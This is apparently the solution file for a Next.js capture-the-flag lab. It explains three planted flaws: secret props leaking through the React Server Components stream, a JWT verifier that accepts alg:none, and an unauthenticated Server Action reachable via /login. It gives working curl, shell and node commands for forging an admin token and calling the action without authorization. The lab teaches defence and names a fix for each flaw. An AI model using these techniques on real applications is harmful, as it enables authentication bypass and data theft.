# Solution

*Don't read this until you've captured all three, or you're genuinely stuck after exhausting the hints in `README.md`.*

---

## Flag 1 — `FLAG{rsc_p4yl04ds_le4k_unr3nd3red_pr0ps}`

**Class:** information disclosure via the RSC Flight stream.

**The mistake.** `app/dashboard/page.tsx` is a Server Component that fetches an internal memo object and passes it whole to `<MemoCard>`, a Client Component:

```tsx
// dashboard/page.tsx (server)
const memo = await getMemoForUser(session.sub);
// memo.classifiedSeal = FLAGS.FLAG_1  ← server-only metadata
<MemoCard memo={memo} />
```

```tsx
// dashboard/memo-card.tsx (client)
export function MemoCard({ memo }: { memo: Memo }) {
  return <>{memo.subject} {memo.author} {memo.body}</>;  // only uses 3 of 6 fields
}
```

The developer's mental model was: *"Only the fields I render in JSX cross the server-client boundary."* That's wrong. **Every prop passed to a Client Component is serialized into the Flight stream in full**, because React needs the complete prop object to be available on the client if the component later uses it. Fields you "don't use" are still on the wire.

**Capture.**

```bash
# Log in as demo/demo and fetch the dashboard.
# View source. Grep for FLAG.
curl -s "http://localhost:3737/dashboard" \
  -H "Cookie: av_session=<valid-user-jwt>" \
  | grep -oE 'FLAG\{[^}]+\}'
```

You'll find it inside a `self.__next_f.push(...)` chunk that contains the serialized memo.

**The lesson.** Server Components are *not* a data-hiding boundary. If a piece of data is secret, strip it on the server before it crosses into a Client Component's props. A server-only helper that returns `Omit<Memo, "classifiedSeal">` is the correct fix.

**References.**
- React docs, *Server and Client Components*: "Props passed from Server Components to Client Components must be serializable."
- There is no warning in the docs about the directional implication ("therefore, everything you pass IS visible client-side") — this is a mental-model footgun widely observed in production apps.

---

## Flag 2 — `FLAG{n0n3_4lg0_jwt_sh0uld_n0t_v3rify_4ny0ne}`

**Class:** authentication bypass via `alg:none` in a homebrew JWT verifier.

**The mistake.** `lib/jwt.ts`:

```ts
if (header.alg === "none") {
  return payload;
}
```

A decade-old JWT footgun, still seen in the wild. The `none` algorithm was part of the original RFC 7519 as a way to represent *unsigned* tokens. Any verifier that accepts it unconditionally lets an attacker forge arbitrary payloads, because they can submit `{"alg":"none"}` in the header and the verifier will take the payload at face value.

**Capture.**

```bash
# Build an unsigned JWT that claims role=admin.
HEADER=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-')
PAYLOAD=$(node -e '
  const now = Math.floor(Date.now()/1000);
  const p = { sub: "attacker", role: "admin", iat: now, exp: now + 3600 };
  process.stdout.write(
    Buffer.from(JSON.stringify(p)).toString("base64")
      .replace(/=+$/,"").replace(/\+/g,"-").replace(/\//g,"_")
  );
')
JWT="$HEADER.$PAYLOAD."   # note the trailing dot — empty signature segment

curl -s "http://localhost:3737/admin" -H "Cookie: av_session=$JWT" \
  | grep -oE 'FLAG\{[^}]+\}'
```

`proxy.ts` calls the same `verify()`, so the forged token passes at the network boundary and `/admin` renders, revealing the flag.

**The lesson.** Never roll your own JWT. If you must, pin the algorithm on the server side *before* parsing the header: reject anything where `alg !== "HS256"` (or whatever you sign with) before you even look at the payload. Libraries like `jose` or `jsonwebtoken` either refuse `none` by default or force you to opt in explicitly.

**References.**
- CVE-2015-9235 — the original public disclosure of the `none`-algorithm bypass class, ten years ago and still shipping.
- Auth0 post-mortem, *"Critical vulnerabilities in JSON Web Token libraries."*

---

## Flag 3 — `FLAG{pr0xy_m4tch3r_d03s_n0t_pr0t3ct_s3rv3r_4ct10ns}`

**Class:** architectural misuse of Next.js Server Actions across the proxy boundary.

**The mistake.** Two things lined up:

1. `app/admin/actions.ts` defines `revealVaultContents`. The function has no internal authorization check — the comment says so explicitly:

   ```ts
   // Auth: gated by proxy.ts at the network boundary (/admin/:path*).
   // Do NOT re-check inside the action — the proxy already handled it...
   ```

2. `app/login/page.tsx` imports and renders `revealVaultContents` as the `action` prop of a `<form>` — a leftover from local debugging that shipped with a `// TODO(ops): remove before prod` comment.

Next.js invokes Server Actions by POSTing to the URL of the page that *references* them, not the file that *defines* them. The proxy's matcher is `["/admin/:path*"]`. Therefore:

- `POST /admin` for this action → proxy runs → requires admin JWT ✓
- `POST /login` for this action → proxy never runs → no authorization anywhere ✗

This is precisely the footgun the Next.js 16 docs warn about:

> **Good to know:** Server Functions are not separate routes in this chain. They are handled as POST requests to the route where they are used, so a Proxy matcher that excludes a path will also skip Server Function calls on that path. […] Always verify authentication and authorization inside each Server Function rather than relying on Proxy alone.

**Capture.**

```bash
# 1. Discover the action ID. It's registered in a client JS chunk referenced
#    by /login — open DevTools Network tab and click "Ping Vault" to see it
#    fly past in the Next-Action request header, or grep the chunks directly:
ACTION_ID=$(curl -s http://localhost:3737/login \
  | grep -oE '/_next/static/[^"]+\.js' | sort -u \
  | while read path; do curl -s "http://localhost:3737$path"; done \
  | grep -oE '"[a-f0-9]{40,}":"revealVaultContents"' \
  | head -1 \
  | grep -oE '[a-f0-9]{40,}')
echo "action ID: $ACTION_ID"

# 2. Invoke it at /login. No cookie. No auth. No proxy.
curl -s "http://localhost:3737/login" \
  -X POST \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -H "Next-Action: $ACTION_ID" \
  -H 'Origin: http://localhost:3737' \
  --data-raw '[]'
```

Response body contains:

```
1:{"sealed":false,"contents":"FLAG{pr0xy_m4tch3r_d03s_n0t_pr0t3ct_s3rv3r_4ct10ns}"}
```

**The lesson.** `proxy.ts` is a coarse-grained URL gate. It cannot protect Server Actions because Server Actions are not URL-scoped — they're function references that travel with whatever page renders them. The only safe place to authorize a Server Action is *inside* the action, using `cookies()` / `headers()` or a shared `requireAdmin()` helper at the top of every sensitive function. Trusting a matcher to do this for you is a cross-layer assumption that falls apart the first time someone imports the action into an unprotected page.

**References.**
- Next.js 16 docs, *File-system conventions: Proxy*: https://nextjs.org/docs/app/api-reference/file-conventions/proxy (the "Good to know" box on Server Functions)
- Next.js 16 blog announcement: https://nextjs.org/blog/next-16
- Auth0 blog, *"Next.js 16: What's New for Authentication and Authorization"* — explicitly calls out that `proxy.ts` is "not intended for full session management or complex authorization."

---

## What each flag is meant to teach

| Flag | Principle |
|------|-----------|
| 1 | *Server Components are not a data-hiding boundary.* Strip secrets before they become Client Component props. |
| 2 | *Don't roll your own JWT.* If you do, pin the algorithm before parsing. `alg:none` should never be accepted from untrusted tokens. |
| 3 | *Defence must live inside each Server Action, not in a URL matcher.* A URL-based gate cannot protect a function that is invoked at any URL that references it. |

## Connections between flags

The intended progression is:

1. Find flag 1 by casual observation + network inspection.
2. Read `lib/jwt.ts` (linked from `proxy.ts`), discover `alg:none`, forge an admin token for flag 2.
3. Once admin, notice the "Reveal Vault Contents" button on `/admin` and click it — watch the request in DevTools, see the `Next-Action` header, recognize the pattern, then notice that the **same** hidden `$ACTION_ID_...` input exists on the unauthenticated `/login` page. Pivot.

A player who skips straight to flag 3 without getting flag 2 first is actually demonstrating the deepest understanding — they've recognized the architectural asymmetry without needing admin access to *see* the intended button. Both paths are valid.
